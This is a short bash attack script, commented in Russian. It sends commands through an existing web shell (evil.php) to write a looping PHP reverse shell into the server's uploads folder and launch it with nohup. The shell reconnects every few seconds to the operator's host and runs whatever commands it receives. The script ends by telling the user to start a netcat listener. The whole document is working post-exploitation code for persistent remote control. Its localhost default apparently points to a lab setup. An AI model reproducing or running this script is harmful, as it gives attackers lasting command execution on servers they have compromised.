#!/bin/bash
# Загружает persistent PHP reverse shell через web-shell (evil.php)
# и запускает его в фоне на сервере.

TARGET="${1:-http://localhost:10010/uploads/evil.php}"
YOUR_IP="${2:-host.docker.internal}"
PORT="${3:-9777}"

echo "[*] Target shell: $TARGET"
echo "[*] Reverse connect to: $YOUR_IP:$PORT"

echo "[*] Uploading persistent reverse shell..."
curl -s -G "$TARGET" --data-urlencode "cmd=cat > /var/www/uploads/persistent.php << 'RSHELL'
<?php
set_time_limit(0);
while(true) {
    \$sock = @fsockopen('$YOUR_IP', $PORT, \$errno, \$errstr, 30);
    if(\$sock) {
        while(\$cmd = fread(\$sock, 2048)) {
            \$output = shell_exec(\$cmd);
            fwrite(\$sock, \$output);
        }
        fclose(\$sock);
    }
    sleep(3);
}
?>
RSHELL"

echo "[*] Starting reverse shell in background..."
curl -s -G "$TARGET" --data-urlencode "cmd=nohup php /var/www/uploads/persistent.php > /dev/null 2>&1 &"

echo "[+] Done. Start listener on your machine:"
echo "    nc -lvnp $PORT"
